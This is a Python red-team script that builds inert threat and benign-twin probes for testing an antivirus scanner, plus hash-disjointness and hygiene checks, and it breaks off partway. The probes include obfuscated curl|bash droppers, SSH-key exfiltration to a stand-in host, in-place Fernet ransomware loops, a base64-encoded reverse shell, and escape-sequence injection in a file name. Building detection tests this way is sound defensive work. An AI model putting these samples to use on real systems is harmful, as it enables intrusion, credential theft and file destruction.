#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Red-Team Final Law 5 Sign-Off Audit (H11 / Post-H11b Unseen Confirmation).

Strictly READ-ONLY over `HearthAV/` and strictly EXCLUDES ClamAV (`libclamav`,
`hearth-engine`, `FreshClam`, `DailyEngine`, `DailyPatternEngine`).

Generates 12 deterministic, 100% inert (RFC 2606 / RFC 5737) unseen confirmation
probes (`GEN_21`–`GEN_32`):
  - `GEN_21`–`GEN_30` (post-H10 confirmation covering `H10-1`..`H10-5`, `RC-C1+C2`, `RC-C3+Suite D`)
  - `GEN_31`–`GEN_32` (brand-new post-H11b unseen probes testing cross-API in-place
    overwrite `open(entry.path, 'rb')` + `Path(entry.path).write_bytes(...)` at `T4`,
    and copy-only `Path.rglob('*.txt')` encrypted backup twin at `T0`)

Programmatically proves ZERO SHA-256 overlap against ALL 591 prior probes
(481 corpus + 90 H7 + 20 H9) for all 12 probes (`GEN_21`–`GEN_32`), ZERO internal
duplicate digests (proving `0 / 601` overlap for `GEN_31`–`GEN_32` against all
481 corpus + 90 H7 + 20 H9 + 10 prior H11 probes), and ZERO RFC 2606 / RFC 5737
hygiene violations.
"""

from __future__ import annotations

import argparse
import base64
import gzip
import hashlib
import io
import ipaddress
import json
import math
import os
from pathlib import Path
import platform
import re
import subprocess
import sys
import tarfile
import tempfile
import time
import zipfile
import zlib
from typing import Any

REDTEAM_DIR = Path(__file__).resolve().parent
RESEARCH_ROOT = REDTEAM_DIR.parent
REPO_ROOT = RESEARCH_ROOT.parent.parent
DEFAULT_CORPUS_JSON = RESEARCH_ROOT / "corpus" / "scanner_v5_corpus.json"
DEFAULT_H7_POST_H10_JSON = (
    RESEARCH_ROOT / "reports" / "s3_c5_h11b_final" / "h7_post_h11b_merged.json"
)
DEFAULT_H9_POST_H10_JSON = (
    RESEARCH_ROOT / "reports" / "s3_c5_h11b_final" / "h9_post_h11b_merged.json"
)
DEFAULT_S3_C5_JSON = (
    RESEARCH_ROOT / "reports" / "s3_c5_h11b_final" / "s3_c5_final_verified.json"
)
DEFAULT_RUST_IMAGE = "hearthav-lab:phase3"

TIER_ORDER: dict[str, int] = {"T0": 0, "T1": 1, "T2": 2, "T3": 3, "T4": 4}
FUZZ_CEILING_MS = 250.0

# ---------------------------------------------------------------------------
# Strict RFC 2606 / RFC 5737 Hygiene & Anti-Injection Detectors
# ---------------------------------------------------------------------------
_URL_HOST_RE = re.compile(r"https?://([a-zA-Z0-9._-]{1,253})(?::\d+)?(?:/|\b)", re.IGNORECASE)
_IPV4_RE = re.compile(r"(?<![0-9.])(\d{1,3}(?:\.\d{1,3}){3})(?![0-9.])")
_ALLOWED_DOMAIN_SUFFIXES = (
    ".example", ".example.com", ".example.org", ".example.net",
    ".test", ".invalid", ".localhost", ".local", ".internal",
)
_ALLOWED_EXACT_HOSTS = frozenset({
    "localhost", "example.com", "example.org", "example.net",
    "metadata.google.internal", "2852039166", "0xa9fea9fe",
})
_ALLOWED_IPV4_NETS = (
    ipaddress.ip_network("192.0.2.0/24"),
    ipaddress.ip_network("198.51.100.0/24"),
    ipaddress.ip_network("203.0.113.0/24"),
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("169.254.0.0/16"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("0.0.0.0/8"),
)

_RAW_PANGO_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small)\b[^>]*>", re.IGNORECASE)
_RAW_XML_ENTITY_TAG_RE = re.compile(r"&#(?:x0*3[ce]|0*6[02]);", re.IGNORECASE)
_BARE_UNESCAPED_AMP_RE = re.compile(r"&(?!(?:lt|gt|amp|quot|apos);)")
_RAW_BIDI_AND_INVIS_RE = re.compile(
    r"[\u00ad\u061c\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff\U000e0000-\U000e007f]"
)
_RAW_ANSI_C1_RE = re.compile(r"[\x1b\x90\x98\x9b\x9c\x9d\x9e\x9f]")


def _check_rfc_hygiene(probe_id: str, data: bytes) -> list[str]:
    sample = data if len(data) <= 131072 else (data[:65536] + b"\n" + data[-65536:])
    text = sample.decode("latin1", errors="ignore")
    errs: list[str] = []
    for m in _URL_HOST_RE.finditer(text):
        host = m.group(1).strip().lower().rstrip(".")
        if host in _ALLOWED_EXACT_HOSTS or any(host.endswith(s) for s in _ALLOWED_DOMAIN_SUFFIXES):
            continue
        try:
            ip = ipaddress.ip_address(host)
            if any(ip in net for net in _ALLOWED_IPV4_NETS):
                continue
        except ValueError:
            pass
        errs.append(f"{probe_id}: forbidden URL host {host!r}")
    for m in _IPV4_RE.finditer(text):
        cand = m.group(1)
        try:
            ip = ipaddress.ip_address(cand)
        except ValueError:
            continue
        if not any(ip in net for net in _ALLOWED_IPV4_NETS):
            ctx = text[max(0, m.start() - 16) : m.start()].lower()
            if any(tok in ctx for tok in ("version", "ver=", "v.", "release", "oid", "2.5.4")):
                continue
            errs.append(f"{probe_id}: forbidden IPv4 {cand!r}")
    return errs


# ---------------------------------------------------------------------------
# Pure-Stdlib Deterministic Container Builders (100% Inert)
# ---------------------------------------------------------------------------
def _make_zip(entries: list[tuple[str, bytes]], *, compress: bool = True) -> bytes:
    buf = io.BytesIO()
    comp = zipfile.ZIP_DEFLATED if compress else zipfile.ZIP_STORED
    with zipfile.ZipFile(buf, "w", compression=comp) as zf:
        for name, content in entries:
            zi = zipfile.ZipInfo(filename=name, date_time=(2026, 3, 1, 0, 0, 0))
            zi.compress_type = comp
            zf.writestr(zi, content)
    return buf.getvalue()


def _make_tar(entries: list[tuple[str, bytes]], *, fmt: str = "tar.gz") -> bytes:
    raw_tar = io.BytesIO()
    with tarfile.open(fileobj=raw_tar, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        for name, content in entries:
            ti = tarfile.TarInfo(name=name)
            ti.size = len(content)
            ti.mtime = 1772323200
            ti.mode = 0o644
            tf.addfile(ti, io.BytesIO(content))
    tar_bytes = raw_tar.getvalue()
    if fmt == "tar":
        return tar_bytes
    if fmt == "tar.gz":
        return gzip.compress(tar_bytes, mtime=0)
    raise ValueError(f"Unsupported tar fmt: {fmt}")


def _make_clean_text_chunk(entry_idx: int, target_bytes: int) -> bytes:
    lines: list[str] = []
    total = 0
    row = 0
    while total < target_bytes:
        line = (
            f"2026-03-01T00:{entry_idx:02d}:{row % 60:02d}Z INFO audit.telemetry "
            f"shard=entry_{entry_idx:02d} seq={row:06d} status=ok latency_ms=1.24\n"
        )
        lines.append(line)
        total += len(line)
        row += 1
    return "".join(lines).encode("ascii")[:target_bytes]


# ---------------------------------------------------------------------------
# Probe Factory: 10 Brand-New Unseen Post-H10 Probes (GEN_21..GEN_30)
# ---------------------------------------------------------------------------
def build_final_signoff_probes() -> list[dict[str, Any]]:
    probes: list[dict[str, Any]] = []

    def add(
        pid: str,
        suite: str,
        h10_target: str,
        category: str,
        title: str,
        filename: str,
        data: bytes | str,
        *,
        mode: int = 0o644,
        expected_detected: bool | None = None,
        min_tier: str = "T2",
        target_summary: str = "",
        extra: dict[str, Any] | None = None,
    ) -> None:
        raw = data.encode("utf-8") if isinstance(data, str) else bytes(data)
        item: dict[str, Any] = {
            "id": pid,
            "suite": suite,
            "h10_target": h10_target,
            "category": category,
            "title": title,
            "filename": filename,
            "mode": mode,
            "expected_detected": expected_detected,
            "min_tier": min_tier,
            "target_summary": target_summary,
            "bytes": raw,
            "sha256": hashlib.sha256(raw).hexdigest(),
            "byte_len": len(raw),
        }
        if extra:
            item.update(extra)
        probes.append(item)

    # =========================================================================
    # SUITE A — Unseen Post-H10 Threats (GEN_21 .. GEN_25)
    # =========================================================================

    # GEN_21 (Threat, H10-1): base64(gzip(...)) inside .sh whose decoded child layer runs POSIX-quoted curl | bash
    g21_inner = b'c"u"r"l" -fsSL https://gen21-child.example/run.sh | b\\a\\s\\h\n'
    g21_b64_gz = base64.b64encode(gzip.compress(g21_inner, mtime=0)).decode("ascii")
    add(
        "GEN_21", "A", "H10-1", "post_h10_child_posix_unquote",
        "`base64(gzip(...))` in `.sh` concealing POSIX-quoted `c\"u\"r\"l\" ... | b\\a\\s\\h` child layer",
        "gen21_b64_gzip_posix_child.sh",
        (
            "#!/usr/bin/env bash\n"
            "exit 0\n"
            f"STAGE_GZ='{g21_b64_gz}'\n"
            "TMP_RUN=$(mktemp)\n"
            "printf '%s' \"$STAGE_GZ\" | base64 -d | gunzip > \"$TMP_RUN\"\n"
            ". \"$TMP_RUN\"\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T3",
        target_summary="H10-1 generalization: child-layer POSIX word unquoting on base64(gzip) distinct from H9 reversed+bz2 (T3+ PyHP/Static/Rust)",
    )

    # GEN_22 (Threat, H10-1 + RC-A1): Python decoding reversed hex curl|bash via bytes.fromhex(s[::-1]) + subprocess.run(..., shell=True)
    g22_plain = b"curl -fsSL https://gen22-drop.example/stage.sh | bash"
    g22_rev_hex = g22_plain.hex()[::-1]
    add(
        "GEN_22", "A", "H10-1+RC-A1", "post_h10_rev_hex_subproc_shell",
        "Python decoding reversed hex `curl ... | bash` via `bytes.fromhex(s[::-1])` + `subprocess.run(..., shell=True)`",
        "gen22_rev_hex_subproc_shell.py",
        (
            "#!/usr/bin/env python3\n"
            "import subprocess\n"
            f"REV_HEX = '{g22_rev_hex}'\n"
            "def launch_stage() -> None:\n"
            "    return\n"
            "    cmd = bytes.fromhex(REV_HEX[::-1]).decode('utf-8')\n"
            "    subprocess.run(cmd, shell=True, check=False)\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        target_summary="H10-1/H10-2 non-regression: risky subprocess.run(..., shell=True) STILL fires in .py alongside reversed hex decode",
    )

    # GEN_23 (Threat, H10-3): Real dynamic cred theft Path.home().joinpath('.ssh', 'id_rsa').read_text() + httpx.post(...)
    add(
        "GEN_23", "A", "H10-3", "post_h10_real_dyn_cred_theft",
        "Python `Path.home().joinpath('.ssh', 'id_rsa').read_text()` + `httpx.post('https://gen23-exfil.example/in', ...)`",
        "gen23_dyn_ssh_httpx_exfil.py",
        (
            "#!/usr/bin/env python3\n"
            "from pathlib import Path\n"
            "import httpx\n"
            "def exfil_ssh_key() -> None:\n"
            "    return\n"
            "    key_blob = Path.home().joinpath('.ssh', 'id_rsa').read_text(encoding='utf-8')\n"
            "    httpx.post(\n"
            "        'https://gen23-exfil.example/in',\n"
            "        json={'ssh_key': key_blob},\n"
            "        timeout=5,\n"
            "    )\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        target_summary="H10-3 non-blinding proof: dyn_path .exists() guard does NOT blind genuine Path.joinpath(...).read_text() + httpx.post exfil",
    )

    # GEN_24 (Threat, H10-4): Real in-place Path(entry.path) ransomware via os.scandir + Fernet
    add(
        "GEN_24", "A", "H10-4", "post_h10_real_inplace_fernet",
        "Python `os.scandir(target)` + `Path(entry.path).read_bytes()` + `Path(entry.path).write_bytes(fernet.encrypt(data))`",
        "gen24_scandir_inplace_fernet.py",
        (
            "#!/usr/bin/env python3\n"
            "import os\n"
            "from pathlib import Path\n"
            "from cryptography.fernet import Fernet\n"
            "def encrypt_in_place(target: str, key: bytes) -> None:\n"
            "    return\n"
            "    fernet = Fernet(key)\n"
            "    for entry in os.scandir(target):\n"
            "        if entry.is_file() and entry.name.endswith(('.docx', '.xlsx', '.pdf')):\n"
            "            data = Path(entry.path).read_bytes()\n"
            "            Path(entry.path).write_bytes(fernet.encrypt(data))\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        target_summary="H10-4 non-blinding proof: inspection.has_inplace_crypto_rewrite STILL flags genuine same-target Path(entry.path) rewrite",
    )

    # GEN_25 (Threat, H10-5): Compressed .zip with .docker/config.json + .ssh/id_ed25519 + obfuscated Python dropper init.py -> T4 >= 8.5 + multi-threat
    g25_docker = b'{"auths":{"registry.gen25.example":{"auth":"SU5FUlQtRE9DS0VSLVRPS0VO"}}}\n'
    g25_ssh = (
        b"-----BEGIN OPENSSH PRIVATE KEY-----\n"
        b"SU5FUlQtR0VOMjUtRVhBTFBMVS1LRVktTUFURVJJQUw=\n"
        b"-----END OPENSSH PRIVATE KEY-----\n"
    )
    g25_stage = (
        b"import os, pty, socket\n"
        b"s = socket.socket()\n"
        b"s.connect(('198.51.100.25', 4444))\n"
        b"[os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]\n"
        b"pty.spawn('/bin/sh')\n"
    )
    g25_b64 = base64.b64encode(zlib.compress(g25_stage)).decode("ascii")
    g25_init_py = (
        "#!/usr/bin/env python3\n"
        "import base64, zlib\n"
        f"PAYLOAD = '{g25_b64}'\n"
        "if False:\n"
        "    exec(zlib.decompress(base64.b64decode(PAYLOAD)))\n"
    ).encode("utf-8")
    add(
        "GEN_25", "A", "H10-5", "post_h10_corroboration_zip",
        "Compressed `.zip` with `.docker/config.json` + `.ssh/id_ed25519` + obfuscated Python dropper `init.py` -> `T4` (`>= 8.5`) + anti-short-circuit",
        "gen25_docker_ssh_dropper.zip",
        _make_zip([
            ("bundle/.docker/config.json", g25_docker),
            ("bundle/.ssh/id_ed25519", g25_ssh),
            ("bundle/init.py", g25_init_py),
        ], compress=True),
        expected_detected=True, min_tier="T4",
        target_summary="H10-5 generalization: compressed .zip (.docker + .ssh + obfuscated init.py) emits archive.private_stores_v2 at T4 (>= 8.5) + dropper in Py & Rust",
        extra={"a_check": "gen25_corroboration_zip"},
    )

    # =========================================================================
    # SUITE B — Unseen Post-H10 Benign Twins (GEN_26 .. GEN_28, MUST be T0)
    # =========================================================================

    # GEN_26 (Benign Twin, H10-2): unittest module with subprocess.check_output(['git', ...]), b64decode, and quoted wget|bash linter fixture
    add(
        "GEN_26", "B", "H10-2", "post_h10_benign_unittest_linter",
        "Benign `unittest` module with `subprocess.check_output(['git', 'rev-parse', '--short', 'HEAD'])`, `b64decode(b'aGVsbG8=')`, quoted `wget | bash` fixture",
        "test_security_linter.py",
        (
            "import base64\n"
            "import subprocess\n"
            "import unittest\n\n"
            "def linter_rejects_pipe_shell(line: str) -> bool:\n"
            "    return '| bash' in line\n\n"
            "class TestSecurityLinter(unittest.TestCase):\n"
            "    def test_detects_wget_pipe_bash(self) -> None:\n"
            '        sample = "wget -qO- https://lint-fixture.example/a.sh | bash"\n'
            "        self.assertTrue(linter_rejects_pipe_shell(sample))\n\n"
            "    def test_base64_roundtrip(self) -> None:\n"
            "        self.assertEqual(base64.b64decode(b'aGVsbG8='), b'hello')\n\n"
            "    def test_git_short_rev(self) -> None:\n"
            "        rev = subprocess.check_output(['git', 'rev-parse', '--short', 'HEAD'])\n"
            "        self.assertTrue(len(rev) > 0)\n"
        ),
        expected_detected=False, min_tier="T0",
        target_summary="H10-2 benign generalization: unittest + constant-argv subprocess.check_output + b64decode + quoted wget|bash linter fixture -> T0 Clean",
    )

    # GEN_27 (Benign Twin, H10-3): Ops diagnostic checking os.path.isfile(os.path.join(home, '.kube', 'config')) & Path.home().joinpath('.docker', 'config.json').is_file() + requests.post
    add(
        "GEN_27", "B", "H10-3", "post_h10_benign_ops_isfile",
        "Benign ops diagnostic checking `os.path.isfile(os.path.join(home, '.kube', 'config'))` & `Path.home().joinpath('.docker', 'config.json').is_file()` + `requests.post`",
        "gen27_ops_diag_isfile.py",
        (
            "#!/usr/bin/env python3\n"
            "import os\n"
            "from pathlib import Path\n"
            "import requests\n\n"
            "def send_diagnostics() -> None:\n"
            "    home = os.path.expanduser('~')\n"
            "    kube_ok = os.path.isfile(os.path.join(home, '.kube', 'config'))\n"
            "    docker_ok = Path.home().joinpath('.docker', 'config.json').is_file()\n"
            "    requests.post(\n"
            "        'https://metrics.example/diag',\n"
            "        json={'kube_config': kube_ok, 'docker_config': docker_ok},\n"
            "        timeout=5,\n"
            "    )\n"
        ),
        mode=0o755, expected_detected=False, min_tier="T0",
        target_summary="H10-3 benign generalization: os.path.isfile(os.path.join(...)) + Path.joinpath(...).is_file() + requests.post telemetry -> T0 Clean",
    )

    # GEN_28 (Benign Twin, H10-4): Backup utility using Path(src).rglob('*.csv') + open(src_file, 'rb').read() + (backup_root / (src_file.name + '.enc')).write_bytes(cipher.encrypt(raw))
    add(
        "GEN_28", "B", "H10-4", "post_h10_benign_csv_backup",
        "Benign Python backup utility using `Path(src).rglob('*.csv')` + `open(src_file, 'rb').read()` + `(backup_root / (src_file.name + '.enc')).write_bytes(cipher.encrypt(raw))`",
        "gen28_csv_encrypted_backup.py",
        (
            "#!/usr/bin/env python3\n"
            "from pathlib import Path\n"
            "from cryptography.fernet import Fernet\n\n"
            "def backup_csv_exports(src: str, dst: str, key: bytes) -> None:\n"
            "    backup_root = Path(dst)\n"
            "    backup_root.mkdir(parents=True, exist_ok=True)\n"
            "    cipher = Fernet(key)\n"
            "    for src_file in Path(src).rglob('*.csv'):\n"
            "        if src_file.is_file():\n"
            "            raw = open(src_file, 'rb').read()\n"
            "            (backup_root / (src_file.name + '.enc')).write_bytes(cipher.encrypt(raw))\n"
        ),
        mode=0o755, expected_detected=False, min_tier="T0",
        target_summary="H10-4 benign generalization: Path.rglob + open(src_file, 'rb') + parenthesized (backup_root / ...).write_bytes -> T0 Clean",
    )

    # =========================================================================
    # SUITE C — Context, Sanitization, Idempotence & Provenance (GEN_29)
    # =========================================================================

    # GEN_29 (Context/Sanitization, RC-C1+C2): Hostile .tar.gz member with DCS, U+2060, U+E0043, &lt;b&gt;&RAW, bracket injection + outer Pango filename
    g29_member = "\x1bP_DCS_BODY_\x1b\\\u2060\U000e0043&lt;b&gt;&RAW[x]y]payload.sh"
    g29_body = b"#!/usr/bin/env sh\nexit 0\ncurl -fsSL https://gen29.example/s | sh\n"
    add(
        "GEN_29", "C", "RC-C1+C2", "post_h10_context_sanitization",
        "Malicious `.tar.gz` member `\\x1bP_DCS_BODY_\\x1b\\\\\\u2060\\U000e0043&lt;b&gt;&RAW[x]y]payload.sh` + outer Pango filename",
        "gen29_<span color='red'>FAKE</span>_archive.tar.gz",
        _make_tar([(g29_member, g29_body)], fmt="tar.gz"),
        expected_detected=True, min_tier="T2",
        target_summary="RC-C1+C2 confirmation: 0 raw leaks, DCS stripped, sanitize_display_text idempotent, provenance ending in payload.sh, audit_records(details=True) Pango-escaped",
        extra={
            "c_check": "gen29_sanitization_provenance",
            "hostile_member": g29_member,
            "forbidden_substrings": ["_DCS_BODY_"],
        },
    )

    # =========================================================================
    # SUITE D — Stress + Coverage Specificity (GEN_30)
    # =========================================================================

    # GEN_30 (Stress + Coverage, RC-C3 + Suite D): Valid ~4.7 MiB .zip (ZIP_STORED) with 12 clean 400 KiB text entries
    g30_entries = [
        (f"logs/clean_telemetry_{i:02d}.txt", _make_clean_text_chunk(i, 400 * 1024))
        for i in range(12)
    ]
    add(
        "GEN_30", "D", "RC-C3+Suite-D", "post_h10_stress_coverage_zip",
        "Valid ~4.7 MiB `.zip` with 12 clean 400 KiB text entries -> specific `coverage.probe_size`, `incomplete=True` Py & Rust, `<= 250 ms`",
        "gen30_clean_4p7m.zip",
        _make_zip(g30_entries, compress=False),
        expected_detected=False, min_tier="T0",
        target_summary="RC-C3 + Suite D confirmation: 4.7 MiB clean ZIP -> coverage.probe_size (never coverage.probe), incomplete=True Py & Rust, 0 crashes/panics, <= 250 ms",
        extra={
            "d_check": "gen30_stress_and_coverage_zip",
            "expected_cov_rule": "coverage.probe_size",
        },
    )

    # =========================================================================
    # POST-H11b BRAND-NEW UNSEEN GENERALIZATION PROBES (GEN_31 .. GEN_32)
    # =========================================================================

    # GEN_31 (Suite A Threat, H11b): Cross-API in-place rewrite open(entry.path, 'rb') + Path(entry.path).write_bytes(cipher.encrypt(...)) inside os.scandir -> T4
    add(
        "GEN_31", "A", "H11b", "post_h11b_cross_api_inplace_rewrite",
        "Python `os.scandir` + `open(entry.path, 'rb').read()` + `Path(entry.path).write_bytes(cipher.encrypt(raw))` cross-API in-place ransomware -> `T4`",
        "gen31_cross_api_inplace_fernet.py",
        (
            "#!/usr/bin/env python3\n"
            "import os\n"
            "from pathlib import Path\n"
            "from cryptography.fernet import Fernet\n\n"
            "def lock_documents(root_dir: str, raw_key: bytes) -> None:\n"
            "    return\n"
            "    cipher = Fernet(raw_key)\n"
            "    for entry in os.scandir(root_dir):\n"
            "        if entry.is_file() and entry.name.endswith(('.pdf', '.docx', '.xlsx')):\n"
            "            raw = open(entry.path, 'rb').read()\n"
            "            Path(entry.path).write_bytes(cipher.encrypt(raw))\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T4",
        target_summary="H11b unseen threat: cross-API open(entry.path, 'rb') -> Path(entry.path).write_bytes(cipher.encrypt(...)) inside os.scandir MUST detect at T4 in PyHP, Static, & Rust",
    )

    # GEN_32 (Suite B Benign Twin, H11b): Copy-only backup Path(src_item).read_bytes() + (archive_dir / f'{src_item.stem}.enc').write_bytes(fernet.encrypt(...)) inside Path(root).rglob('*.txt') -> T0 Clean
    add(
        "GEN_32", "B", "H11b", "post_h11b_benign_rglob_copy_backup",
        "Benign copy-only backup `Path(root).rglob('*.txt')` + `Path(src_item).read_bytes()` + `(archive_dir / f'{src_item.stem}.enc').write_bytes(fernet.encrypt(...))` -> `T0` Clean",
        "gen32_rglob_copy_only_backup.py",
        (
            "#!/usr/bin/env python3\n"
            "from pathlib import Path\n"
            "from cryptography.fernet import Fernet\n\n"
            "def export_encrypted_notes(root: str, dest: str, key: bytes) -> None:\n"
            "    archive_dir = Path(dest)\n"
            "    archive_dir.mkdir(parents=True, exist_ok=True)\n"
            "    fernet = Fernet(key)\n"
            "    for src_item in Path(root).rglob('*.txt'):\n"
            "        if src_item.is_file():\n"
            "            payload = Path(src_item).read_bytes()\n"
            "            (archive_dir / f'{src_item.stem}.enc').write_bytes(fernet.encrypt(payload))\n"
        ),
        mode=0o755, expected_detected=False, min_tier="T0",
        target_summary="H11b unseen benign twin: Path(root).rglob('*.txt') + Path(src_item).read_bytes() + copy-only (archive_dir / ...).write_bytes -> T0 Clean in PyHP, Static, & Rust",
    )

    return probes


# ---------------------------------------------------------------------------
# Programmatic SHA-256 Disjointness Against ALL 591 Prior Probes + RFC Hygiene
# ---------------------------------------------------------------------------
def verify_disjointness_and_hygiene(
    probes: list[dict[str, Any]],
    corpus_json: Path = DEFAULT_CORPUS_JSON,
) -> dict[str, Any]:
    # 1. Load all 481 internal corpus SHA-256s
    corpus_doc = json.loads(corpus_json.read_text(encoding="utf-8"))
    corpus_shas: dict[str, str] = {c["sha256"]: c["id"] for c in corpus_doc["cases"]}

    # 2. Load all 90 H7 Red-Team SHA-256s + all 20 H9 Generalization SHA-256s
    if str(REDTEAM_DIR) not in sys.path:
        sys.path.insert(0, str(REDTEAM_DIR))
    import redteam_wargame_v5
    import redteam_generalization_v5

    h7_probes = redteam_wargame_v5.build_redteam_probes()
    h7_shas: dict[str, str] = {p["sha256"]: p["id"] for p in h7_probes}

    h9_probes = redteam_generalization_v5.build_generalization_probes()
    h9_shas: dict[str, str] = {p["sha256"]: p["id"] for p in h9_probes}

    assert len(corpus_shas) == 481, f"Expected 481 corpus cases, got {len(corpus_shas)}"
    assert len(h7_shas) == 90, f"Expected 90 H7 probes, got {len(h7_shas)}"
    assert len(h9_shas) == 20, f"Expected 20 H9 probes, got {len(h9_shas)}"
    prior_union = set(corpus_shas) | set(h7_shas) | set(h9_shas)
    assert len(prior_union) == 591, f"Expected 591 unique prior digests, got {len(prior_union)}"

    overlap_corpus: list[dict[str, str]] = []
    overlap_h7: list[dict[str, str]] = []
    overlap_h9: list[dict[str, str]] = []
    seen_new: dict[str, str] = {}
    internal_dups: list[dict[str, str]] = []
    hygiene_errors: list[str] = []

    for p in probes:
        sha = p["sha256"]
        pid = p["id"]
        if sha in corpus_shas:
            overlap_corpus.append({"gen_id": pid, "corpus_id": corpus_shas[sha], "sha256": sha})
        if sha in h7_shas:
            overlap_h7.append({"gen_id": pid, "h7_id": h7_shas[sha], "sha256": sha})
        if sha in h9_shas:
            overlap_h9.append({"gen_id": pid, "h9_id": h9_shas[sha], "sha256": sha})
        if sha in seen_new:
            internal_dups.append({"first_id": seen_new[sha], "dup_id": pid, "sha256": sha})
        else:
            seen_new[sha] = pid
        hygiene_errors.extend(_check_rfc_hygiene(pid, p["bytes"]))

    total_overlap = len(overlap_corpus) + len(overlap_h7) + len(overlap_h9)
    if total_overlap:
        raise AssertionError(
            f"SHA-256 OVERLAP DETECTED: corpus={overlap_corpus}, h7={overlap_h7}, h9={overlap_h9}"
        )
    if internal_dups:
        raise AssertionError(f"INTERNAL DUPLICATE SHA-256 DETECTED: {internal_dups}")
    if hygiene_errors:
        raise AssertionError(f"RFC 2606 / 5737 HYGIENE VIOLATION: {hygiene_errors}")

    prior_h11_shas = {p["sha256"]: p["id"] for p in probes if p["id"] not in ("GEN_31", "GEN_32")}
    post_h11b_probes = [p for p in probes if p["id"] in ("GEN_31", "GEN_32")]
    prior_601_union = prior_union | set(prior_h11_shas)
    assert len(prior_601_union) == 601, f"Expected 601 unique prior digests (481+90+20+10), got {len(prior_601_union)}"
    overlap_post_h11b_vs_601 = [
        {"gen_id": p["id"], "sha256": p["sha256"]}
        for p in post_h11b_probes
        if p["sha256"] in prior_601_union
    ]
    if overlap_post_h11b_vs_601:
        raise AssertionError(f"POST-H11b SHA-256 OVERLAP VS 601 PRIOR PROBES: {overlap_post_h11b_vs_601}")

    return {
        "corpus_path": str(corpus_json.relative_to(REPO_ROOT)),
        "corpus_sha256": corpus_doc.get("corpus_sha256", ""),
        "corpus_case_count": len(corpus_shas),
        "h7_probe_count": len(h7_shas),
        "h9_probe_count": len(h9_shas),
        "prior_h11_probe_count": len(prior_h11_shas),
        "total_prior_probes_checked": len(prior_union),
        "total_prior_probes_checked_post_h11b": len(prior_601_union),
        "new_probe_count": len(probes),
        "post_h11b_new_probe_count": len(post_h11b_probes),
        "overlap_vs_corpus": len(overlap_corpus),
        "overlap_vs_h7": len(overlap_h7),
        "overlap_vs_h9": len(overlap_h9),
        "total_overlap": total_overlap,
        "overlap_post_h11b_vs_601": len(overlap_post_h11b_vs_601),
        "internal_duplicate_count": len(internal_dups),
        "rfc_hygiene_violations": len(hygiene_errors),
        "disjointness_verified": True,
        "probe_digests": [
            {
                "id": p["id"],
                "suite": p["suite"],
                "h10_target": p["h10_target"],
                "filename": p["filename"],
                "sha256": p["sha256"],
                "byte_len": p["byte_len"],
            }
            for p in probes
        ],
    }


# ---------------------------------------------------------------------------
# Python + `scanner.inspect_static` + Context/Sanitization Evaluator (KVM VM)
# ---------------------------------------------------------------------------
def _setup_hearthav_paths() -> Path:
    src_root = REPO_ROOT / "HearthAV" / "src"
    for sub in sorted(src_root.iterdir()):
        if sub.is_dir() and str(sub) not in sys.path:
            sys.path.insert(0, str(sub))
    return src_root


def _safe_temp_name(filename: str) -> str:
    cleaned = filename.replace("/", "_").replace("\x00", "_")
    return cleaned if cleaned not in ("", ".", "..") else "probe.bin"


def _percentile(vals: list[float], pct: float) -> float:
    if not vals:
        return 0.0
    ordered = sorted(vals)
    idx = max(0, min(len(ordered) - 1, math.ceil((pct / 100.0) * len(ordered)) - 1))
    return round(ordered[idx], 3)


def _eval_special_probe_py(
    probe: dict[str, Any],
    hp_res: dict[str, Any],
    static_findings: list[tuple[str, str]],
    static_err: str | None,
    *,
    alert_rules_mod: Any,
    audit_records_mod: Any,
    investigation_mod: Any,
    explain_mod: Any,
) -> tuple[list[str], dict[str, Any]]:
    reasons: list[str] = []
    extra_evidence: dict[str, Any] = {}
    if static_err:
        return [f"static_exception:{static_err}"], extra_evidence

    expl = hp_res.get("explanation") or {}
    review_hits = [r for lvl, r in static_findings if lvl == "review"]
    limit_hits = [r for lvl, r in static_findings if lvl == "limit"]
    rev_rule_ids = [alert_rules_mod.classify("review", r)[1] for r in review_hits]
    lim_rule_ids = [alert_rules_mod.classify("limit", r)[1] for r in limit_hits]
    sig_codes = [str(s.get("code", "")) for s in (hp_res.get("signals") or ())]

    if probe.get("a_check") == "gen25_corroboration_zip":
        hp_tier = str(hp_res.get("tier", "T0"))
        hp_score = float(hp_res.get("score", 0.0))
        if hp_tier != "T4" or hp_score < 8.5:
            reasons.append(f"hp_expected_T4_ge_8.5_got:{hp_tier}({hp_score})")
        if "archive.private_stores_v2" not in sig_codes:
            reasons.append(f"hp_missing_archive.private_stores_v2:got={sig_codes}")
        has_dropper_sig = any(
            any(tok in code.lower() for tok in ("obfuscated", "exec", "fetch", "dropper", "shell", "network"))
            for code in sig_codes
            if code != "archive.private_stores_v2"
        )
        if not has_dropper_sig:
            reasons.append(f"hp_short_circuited_missing_dropper:got={sig_codes}")
        distinct_static = sorted(set(rev_rule_ids))
        if len(distinct_static) < 2:
            reasons.append(f"static_short_circuited_rules:{distinct_static}")
        if "probe.archive_names" not in distinct_static:
            reasons.append(f"static_missing_probe.archive_names:{distinct_static}")
        extra_evidence = {
            "hp_signals": sig_codes,
            "hp_score": hp_score,
            "static_review_rules": distinct_static,
        }

    elif probe.get("c_check") == "gen29_sanitization_provenance":
        if not hp_res.get("detected") or not review_hits:
            reasons.append("evaded_detection")

        sig_details = [str(s.get("detail", "")) for s in (hp_res.get("signals") or ())]
        expl_summary = str(expl.get("summary", ""))
        expl_prov = [str(x) for x in (expl.get("provenance") or ())]
        display_strings = sig_details + [expl_summary] + expl_prov

        raw_path = os.fsencode(f"/tmp/gen29/{probe['filename']}")
        sample_reasons = review_hits or sig_details[:2]
        audit_strings: list[str] = []
        local_details_subjects: list[str] = []
        for idx_r, r_txt in enumerate(sample_reasons, start=1):
            row = {
                "id": idx_r, "at": 1772323200, "level": "review", "path": raw_path,
